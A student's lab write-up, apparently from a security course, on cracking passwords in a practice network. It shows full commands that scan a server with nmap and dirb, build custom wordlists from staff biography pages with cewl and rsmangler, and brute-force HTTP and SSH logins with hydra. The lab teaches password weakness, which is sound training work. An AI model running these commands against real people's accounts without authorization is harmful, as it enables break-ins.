# Lab

This lab teaches students to guess passwords by creating custom word lists from target information. Students start by using DNS to find the hostname of a server, then scan it to see what services are running and search for hidden web directories. They use a tool called cewl to pull words from employee biography pages on the target website, then run those words through rsmangler to create variations—adding numbers, changing capitalization, and swapping letters for symbols. Students then use these modified word lists with tools like hydra or medusa to try logging into password-protected web directories and SSH accounts. The lab demonstrates that passwords based on personal information are easier to crack than random strings, and ends with students examining their own password habits to see if they're making similar mistakes.

## Using the known DNS Server (10.0.5.20) perform an nslookup against 10.0.5.21 to determine the hostname

Refer to the top of [[DNS Enumeration]]  to see how we found the open DNS server

<img width="362" height="64" alt="image" src="https://github.com/user-attachments/assets/339c10d9-2f6e-4996-91bf-b4dde822d282" />

## Hacking the Shire Staff

### Wordlists and Dictionaries

Password-guessing tools use wordlists/dictionaries to test combinations of usernames and passwords. Many files are available to download but crawling websites is a useful way to gather words/usernames that may be uniquely associated with a particular organization.

### cewl

The Custom Wordlist Generator(cewl) included in Kali, crawls websites and creates a custom wordlist. 

#### Context

<img width="1160" height="622" alt="image" src="https://github.com/user-attachments/assets/a31267a2-708c-4933-80ee-dd9e0f32b3d2" />

The webpage has multiple other pages within it, Frodo, Pippin, Bilbo, and Samwise

#### Use cewl to create a custom wordlist for the shire bio pages

```bash
cewl http://10.0.5.21/bios/frodo -w frodo.txt
cewl http://10.0.5.21/bios/pippin -w pippin.txt
cewl http://10.0.5.21/bios/bilbo -w bilbo.txt
cewl http://10.0.5.21/bios/samwise -w samwise.txt
```
This crawls each `/bios` page and exports them to a txt (worldlist) associated with the page that was crawled

#### Create a separate, shortened worldlist for each member  

There is a ton of words in the initial custom wordlists we made, chose the 4-5 of the most unique words in each wordlist and add them to a new .txt, member_short.txt



## rsmangler

rsmangler takes a list of words and generates variations by changing capitalization, substituting letters with numbers or symbols, and adding characters like numbers or special symbols at the end. It creates all the common ways people modify simple words when making passwords, like turning "Frodo" into "Fr0do123" or "FRODO2024!".

### Run rsmangler on each shortened wordlist

```bash
rsmangler --file frodo_short.txt --output frodo_mangled.txt --min 9 --max 12
rsmangler --file pippin_short.txt --output pippin_mangled.txt --min 9 --max 12
rsmangler --file bilbo_short.txt --output bilbo_mangled.txt --min 9 --max 12
rsmangler --file samwise_short.txt --output samwise_mangled.txt --min 9 --max 12
```

`--min 9` = minimum password length 9 characters
`--max 12` = maximum password length 12 characters

## Password Guessing

### Run a scan to determine any listening tcp services to include the service versions

```bash
sudo nmap -sV 10.0.5.21
```

<img width="698" height="212" alt="image" src="https://github.com/user-attachments/assets/8a2ed8d2-fff2-4852-9d67-70f94eb4cda6" />

Both the ssh and http ports are open as well as another named "zues-admin" on port 9090


### dirb
dirb is a web directory scanner that tests common directory and file names against a web server to discover hidden or unlinked content that isn't advertised on the site. It uses a wordlist of typical directory names and reports which ones actually exist on the target server.

```bash
dirb http://10.0.5.21 -r 
```

`-r` (non-recursive): Non-recursion limits the scan to only top-level directories instead of following every discovered directory deeper into the site structure, which keeps the scan fast and results manageable when you're just looking for specific hidden directories

<img width="391" height="450" alt="image" src="https://github.com/user-attachments/assets/23120ef8-6b7e-4d5f-9e52-7786ec756990" />

### Try to access one of the above hidden directories 

<img width="1166" height="371" alt="image" src="https://github.com/user-attachments/assets/b57d94d5-0903-448a-8b7d-44bf4695dd87" />

You'll be prompted with an username and password as it is a protected directory

## Cracking the HTTP Password

### Hydra

hydra is an automated login testing tool that tries username and password combinations from wordlists against various network services like HTTP, SSH, FTP, and others. It sends rapid login attempts to find valid credentials without requiring manual testing of each password.

```bash
hydra -l samwise -P samwise_mangled.txt 10.0.5.21 http-get /admin/
hydra -l frodo -P frodo_mangled.txt 10.0.5.21 http-get /admin/
hydra -l bilbo -P bilbo_mangled.txt 10.0.5.21 http-get /admin/
hydra -l pippin -P pippin_mangled.txt 10.0.5.21 http-get /admin/
```

`-l` = single username to test     
`-P` = password wordlist file   
`http-get` = the service type (HTTP GET with basic auth)    
* Admin is one of the hidden directories we found so we are going to try an access it using ourwordlists we created

#### What a successful crack looks like 

<img width="1124" height="176" alt="image" src="https://github.com/user-attachments/assets/35227fdd-3c55-419d-906b-c605a64cbfa8" />

## Brute Forcing System Accounts

We will be using hydra again for this as you can specify the service type, this time "SSH"

> [!NOTE]
The target server also has SSH login accounts for the same staff members though their names are formatted first.lastname (EX: frodo.baggins)


```bash
hydra -l samwise.gamgee -P samwise_mangled.txt 10.0.5.21 ssh
hydra -l frodo.baggins -P frodo_mangled.txt 10.0.5.21 ssh
hydra -l bilbo.baggins -P bilbo_mangled.txt 10.0.5.21 ssh
hydra -l peregrin.took -P pippin_mangled.txt 10.0.5.21 ssh
```

### What a successful brute force looks like

<img width="1115" height="241" alt="image" src="https://github.com/user-attachments/assets/e7c82014-b13b-4737-9e9e-218779afc12f" />

## Criterion/Reflection

● Are your own passwords guessable?
no    
● Are they repeated over multiple systems and services?
no   
● Are they included in lists such as rockyou?
no   
● How can you improve your password tradecraft?
Generate very complex passwords and store them in a safe location for reference   

● What are you doing right?
Using very complex and completely unguessable passwords
